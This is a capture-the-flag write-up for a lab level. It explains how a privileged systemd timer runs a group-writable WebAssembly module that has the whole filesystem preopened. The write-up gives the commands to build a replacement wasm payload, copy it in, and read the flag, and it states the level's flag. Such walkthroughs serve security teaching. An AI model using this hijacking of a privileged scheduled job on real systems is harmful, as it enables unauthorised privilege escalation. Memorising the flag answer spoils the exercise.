# level05

Flag: `viuaaale9huek52boumoomioc`

**Step 1.** Inspect the level directory and the systemd unit:

```bash
ls -la /opt/snowcrash/level05/
systemctl cat metaverse.service
systemctl list-timers metaverse.timer
id
```

**What we find.** A `metaverse.timer` fires every 30 seconds and runs
`wasmtime --dir=/ /opt/snowcrash/level05/metaverse.wasm` as `flag05`.
The wasm module is group writable by `metaverse` and we are in it.
`--dir=/` preopens the whole filesystem in WASI.

**Step 2.** Build a wasm payload off the box that uses the preopened root
to read the flag and write the result to `/tmp/f05`. The source is in
`resources/payload.wat`:

```bash
wat2wasm resources/payload.wat -o payload.wasm
scp -P 4242 payload.wasm level05@<vm>:/tmp/p.wasm
```

**Step 3.** Replace the module and wait for the timer:

```bash
cp /tmp/p.wasm /opt/snowcrash/level05/metaverse.wasm
sleep 35
cat /tmp/f05
# viuaaale9huek52boumoomioc
```
